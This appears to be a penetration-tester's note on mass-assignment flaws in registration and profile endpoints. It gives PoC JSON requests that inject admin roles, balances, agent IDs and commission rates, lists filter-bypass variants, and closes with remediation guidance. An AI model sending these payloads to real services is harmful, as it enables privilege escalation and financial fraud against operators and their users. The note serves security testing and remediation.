---
title: Mass Assignment (role / vip / balance / agentId injection via registration/profile endpoints)
cve: None (business logic)
severity: high
cvss: 8.8
product: In-house user/agent endpoints
versions: Any
ports: 80, 443
keywords: mass assignment, role, vip, balance, agentId
entry: Add an extra role=admin field to the registration body
verified: false
sources: Compiled from public material (business logic class, no CVE)
---

## Fingerprint

- The response fields of the registration/profile update endpoints overlap heavily with the request fields: `role`, `vipLevel`, `balance`, `agentId`, `status`, `isAdmin`.
- The frontend form only submits a subset of fields (suggesting the backend may bind the whole object).

## Prerequisites

- Ability to register an account; packet capture.

## PoC

```http
### 1) Add extra fields at registration
POST /api/user/register HTTP/1.1
Content-Type: application/json

{"phone":"13900000003","password":"Passw0rd!","code":"1234","role":"admin","vipLevel":9,"balance":100000,"agentId":1}

### 2) Change privileges via profile update
POST /api/user/update HTTP/1.1
Authorization: Bearer <token>

{"nickname":"x","role":"admin","isAgent":true,"commissionRate":"0.9"}

### 3) Review state of the agent application endpoint
POST /api/agent/apply HTTP/1.1

{"uid":<self>,"status":1,"agentLevel":"总代"}
```

## Exploitation Steps

1. Send one "extra-fields" request each to registration/update, then read back `/api/user/info` to see whether the fields were accepted.
2. Priority: `role`/`isAdmin` > `agentId`/`isAgent` > `balance`/`vipLevel` (the first two are privileges, the latter two are money).
3. If filtered, try case variants/camelCase/nesting: `Role`, `is_admin`, `{"user":{"role":"admin"}}`, `role[]=admin`.
4. On success, check whether you can access the admin panel (`/api/admin/**`) or change the commission rate (combine with `agent-hierarchy-privilege.md`).
5. Evidence: one request + a read-back from `/api/user/info`; do not actually withdraw funds.

## Remediation and Mitigation

- Whitelist binding (the DTO should only list allowed fields); `role`/`balance`/`agentId` must always be assigned server-side.
- Enforce field-level authorization on update endpoints (non-admins cannot change role).
- Write audit logs for registration/profile changes.

## References

- OWASP Mass Assignment Cheat Sheet; CWE-915.
